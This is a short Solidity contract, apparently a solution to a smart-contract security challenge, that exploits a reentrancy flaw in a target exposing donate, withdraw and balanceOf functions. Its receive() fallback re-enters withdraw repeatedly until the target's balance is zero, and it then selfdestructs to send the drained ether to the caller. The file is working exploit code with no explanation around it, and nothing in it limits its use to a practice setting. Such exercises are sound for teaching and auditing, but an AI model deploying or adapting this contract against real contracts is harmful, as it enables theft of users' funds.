// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IReentrancy {
    function balanceOf(address _who) external view returns (uint256 balance);

    function withdraw(uint256 _amount) external;

    function donate(address _to) external payable;
}

contract ReentrancyHack {
    IReentrancy public immutable target;

    constructor(address _target) payable {
        target = IReentrancy(_target);
    }

    function attack() external payable {
        target.donate{value: 1e16}(address(this));
        target.withdraw(1e16);

        require(address(target).balance == 0, "amount not 0");
        selfdestruct(payable(msg.sender));
    }

    receive() external payable {
        uint amount = min(1e16, address(target).balance);
        if (amount > 0) {
            target.withdraw(amount);
        }
    }

    function min(uint x, uint y) private pure returns (uint) {
        return x <= y ? x : y;
    }
}
